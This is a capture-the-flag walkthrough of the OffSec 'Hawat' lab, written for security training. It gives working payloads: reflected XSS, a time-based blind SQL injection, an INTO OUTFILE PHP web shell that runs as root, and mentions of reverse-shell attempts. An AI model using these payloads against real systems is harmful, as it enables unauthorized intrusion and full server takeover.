---
layout: post
title: "Hawat - OffSec Proving Grounds Practice"
date: 2026-06-12 10:00:00 +0800
categories: [Walkthroughs, Web Security]
tags: [OffSec, Web, SQLi, Enumeration]
platform: OffSec Proving Grounds
difficulty: Hard
author: dreaith
hidden: true
---

Hawat is rated **Easy** by OffSec but **Very Hard** by the community, and after working through it I understand why. The box runs three separate web apps, and the vulnerable endpoint returns exactly the same page no matter what you send it. So the usual signs of SQL injection (errors, changed results, broken pages) never show up. The only way to spot it is by timing the response.

[portal.offsec.com/machine/hawat-15710/overview/details](https://portal.offsec.com/machine/hawat-15710/overview/details)

![Hawat lab card at 100% progress](/assets/img/posts/hawat/01-lab-card.png)
{: .shadow width="900" }

## I. Enumeration

```bash
nmap -sC -sV -p- --min-rate 5000 <ip address>
```

```
22/tcp    open  ssh    OpenSSH 8.4
17445/tcp open  http   Apache Tomcat, "Issue Tracker"
30455/tcp open  http   nginx 1.18.0, "W3.CSS"
50080/tcp open  http   Apache/2.4.46 PHP/7.4.15, "W3.CSS Template"
```

### Port 17445, Issue Tracker

![The Issue Tracker landing page on port 17445](/assets/img/posts/hawat/02-issuetracker-landing.png)
{: .shadow width="900" }

This one is a Spring Boot issue tracker with Register and Sign In. I tried common credentials (`admin:admin`, `admin:password`) with no luck. A `sqlmap` run against a guessed `?id=` parameter came back not injectable.

![Failed login attempt with admin:admin](/assets/img/posts/hawat/03-login-failed.png)
{: .shadow width="900" }

![sqlmap against the guessed ?id= parameter, not injectable](/assets/img/posts/hawat/04-sqlmap-id-notinjectable.png)
{: .shadow width="900" }

After registering and logging in, two new pages appear: `/issue/list` and `/user/list`, both with Edit and Delete buttons.

![Signed-in issue list view](/assets/img/posts/hawat/05-issuelist-after-login.png)
{: .shadow width="900" }

![Annotated notes on the discovered /issue/list and /user/list URLs](/assets/img/posts/hawat/06-urls-discovered.png)
{: .shadow width="900" }

Editing a user goes to `/user/edit/<id>`. Changing the ID shows other users' names (an IDOR), but the likely admin account (ID `1`) didn't exist, so this was a dead end.

![Editing another user via /user/edit/<id> reveals the username "clinton"](/assets/img/posts/hawat/07-user-edit-idor.png)
{: .shadow width="900" }

### Port 30455, nginx / W3.CSS template

![The port 30455 W3.CSS "pizza sale" template site](/assets/img/posts/hawat/08-port30455-landing.png)
{: .shadow width="900" }

The page source had a developer comment: `<!-- Test adds with URL/?title=test -->`.

![View-source showing the developer comment hinting at the ?title=test parameter](/assets/img/posts/hawat/09-devcomment-title-param.png)
{: .shadow width="900" }

Following that hint, whatever I put in `?title=` showed up directly on the page:

![?title=test reflecting into every card on the page](/assets/img/posts/hawat/10-title-param-reflected.png)
{: .shadow width="900" }

I confirmed it with `<script>alert(1)</script>`, which fired:

![The XSS payload firing successfully in the browser, confirming the title parameter is vulnerable](/assets/img/posts/hawat/11-xss-alert-fired.png)
{: .shadow width="900" }

**Reflected XSS confirmed.** A quick `'` to test for SQL injection didn't break anything. This parameter just gets pasted into the page; it never touches a database.

![?title=' OR SLEEP(5)=' reflecting back as literal text instead of executing](/assets/img/posts/hawat/12-sqli-quote-literal.png)
{: .shadow width="900" }

`sqlmap` agreed: it flagged the parameter as a likely XSS but not injectable for SQL:

![sqlmap against ?title=test, confirms the XSS heuristic, not injectable for SQLi](/assets/img/posts/hawat/13-sqlmap-title-xss-heuristic.png)
{: .shadow width="900" }

A `gobuster` run against this port found `phpinfo.php`, which leaked `DOCUMENT_ROOT=/srv/http`. That detail matters later.

![The phpinfo.php page leaking DOCUMENT_ROOT=/srv/http](/assets/img/posts/hawat/16-phpinfo-leak.png)
{: .shadow width="900" }

### Port 50080, PHP pizza template

```bash
gobuster dir -u http://<ip>:50080 -w /usr/share/wordlists/dirb/common.txt
```

![gobuster against port 50080, finding /images/ and /4/](/assets/img/posts/hawat/14-gobuster-50080.png)
{: .shadow width="900" }

It found `/images/` and `/4/`, both dead ends (`/4/` only had a stray `w3.css` file).

![Index of /4/, just a lone w3.css file](/assets/img/posts/hawat/15-index-of-4.png)
{: .shadow width="900" }

## Finding the Vulnerable Endpoint

Back on port 17445, I created a "New Issue" with an XSS payload to try to steal an admin's cookie. Nothing fired.

![A "New Issue" with an XSS payload targeting document.cookie, this one didn't fire](/assets/img/posts/hawat/17-newissue-xss-payload.png)
{: .shadow width="900" }

Instead, I captured the "New Issue" POST request in Burp and ran `sqlmap` on the saved request. That tests **both** the `message` and `priority` parameters automatically:

![Burp Proxy intercepting the POST /issue/save request](/assets/img/posts/hawat/18-burp-intercept-issuesave.png)
{: .shadow width="900" }

```bash
sqlmap -r issue_edit.req --batch --dbs --level=3 --risk=2
```

Both parameters came back "not injectable", **but** the run logged **111 internal server errors (500)**. That many errors means my input was breaking something, even if sqlmap couldn't say what.

![sqlmap logging 111 internal server errors (500) during the run](/assets/img/posts/hawat/19-sqlmap-500errors.png)
{: .shadow width="900" }

sqlmap finding nothing doesn't mean the app is safe, only that those two parameters weren't it. So I switched to manual testing. Spring Boot apps usually name their URLs `/entity/action`, so I guessed URLs in that pattern to find endpoints sqlmap never saw. That turned up an undocumented one:

```
POST /issue/checkByPriority
```

- `GET` → 405 Method Not Allowed (so the endpoint exists, but only accepts POST)
- `POST priority=High` → 200 OK with the issue list HTML

### Confirming time-based blind SQLi

```bash
time curl -s -b "JSESSIONID=<session>" -X POST \
  -d "priority=High' AND SLEEP(5)-- -" \
  "http://<IP>:17445/issue/checkByPriority"
```

The response took about 5 seconds and the page looked exactly the same: classic **time-based blind SQL injection**. The `priority` value goes straight into a MySQL query. You never see the query's result on the page, but it *does* run.

## Writing a Web Shell

Since my SQL was running on MySQL, I checked whether the database could write files (the `FILE` privilege):

**Step 1, Confirm FILE privilege and write access to `/srv/http`:**

```bash
curl -s -b "JSESSIONID=<session>" -X POST \
  --data-urlencode "priority=High' UNION SELECT 'test' INTO OUTFILE '/srv/http/test.txt'-- -" \
  "http://<IP>:17445/issue/checkByPriority"

curl http://<IP>:30455/test.txt
# -> test
```

![Sending the UNION SELECT ... INTO OUTFILE request via curl](/assets/img/posts/hawat/20-curl-outfile-write.png)
{: .shadow width="900" }

![Confirming test.txt was written and is served on port 30455](/assets/img/posts/hawat/21-curl-testtxt-confirm.png)
{: .shadow width="900" }

It worked. The database can write files, **and** it can write into `/srv/http`, the web root of the site on port 30455 (the path leaked by `phpinfo.php` earlier). So anything I write there gets served by that site.

**Step 2, Drop a PHP web shell:**

```bash
curl -s -b "JSESSIONID=<session>" -X POST \
  --data-urlencode "priority=High' UNION SELECT '<?php echo system(\$_GET[\"cmd\"]); ?>' INTO OUTFILE '/srv/http/cmd.php'-- -" \
  "http://<IP>:17445/issue/checkByPriority"
```

**Step 3, Trigger it:**

```bash
curl "http://<IP>:30455/cmd.php?cmd=id"
# uid=0(root) gid=0(root) groups=0(root)
```

![Triggering the dropped web shell and confirming it runs as uid=0 (root)](/assets/img/posts/hawat/22-curl-cmdphp-root.png)
{: .shadow width="900" }

The web shell runs as **root**.

## Capturing the Flag

My reverse shell attempts (`bash -i >& /dev/tcp/...`, mkfifo shells, base64 piping) all failed silently, because the target can't make outbound connections. That didn't matter, since the web shell already runs commands as root:

```bash
curl -s -G --data-urlencode "cmd=cat /root/proof.txt" "http://<IP>:30455/cmd.php"
```

![Reading /root/proof.txt directly through the web shell](/assets/img/posts/hawat/23-curl-flag-readproof.png)
{: .shadow width="900" }

![Hawat marked as pwned](/assets/img/posts/hawat/24-hawat-pwned.png)
{: .shadow width="900" }

## Summary

1. Enumerate the three web services.
2. Register and log in to unlock `/issue/list` and `/user/list` on port 17445.
3. Find reflected XSS on port 30455, and learn `DOCUMENT_ROOT=/srv/http` from `phpinfo.php`.
4. Find the undocumented `POST /issue/checkByPriority` endpoint.
5. Confirm time-based blind SQLi with `SLEEP(5)` in the `priority` parameter.
6. Use `UNION SELECT .. INTO OUTFILE` to write a PHP web shell to `/srv/http/cmd.php`, which port 30455 serves.
7. Confirm the web shell runs as root.
8. Read `/root/proof.txt` through the web shell.

## Lessons

Don't fully trust sqlmap when it says a parameter isn't injectable. A pile of server errors during testing means your input is reaching something fragile, even if sqlmap can't prove a vulnerability.

SQL injection can exist even when the page never changes, so timing tests like `SLEEP()` are always worth trying.

If services on the same box share files, a database that can write files can drop a web shell for another service to serve. That's how a "blind" SQL injection became full remote code execution here.

And once you can run commands as root, you don't need a reverse shell. You can read the flag through the access you already have.
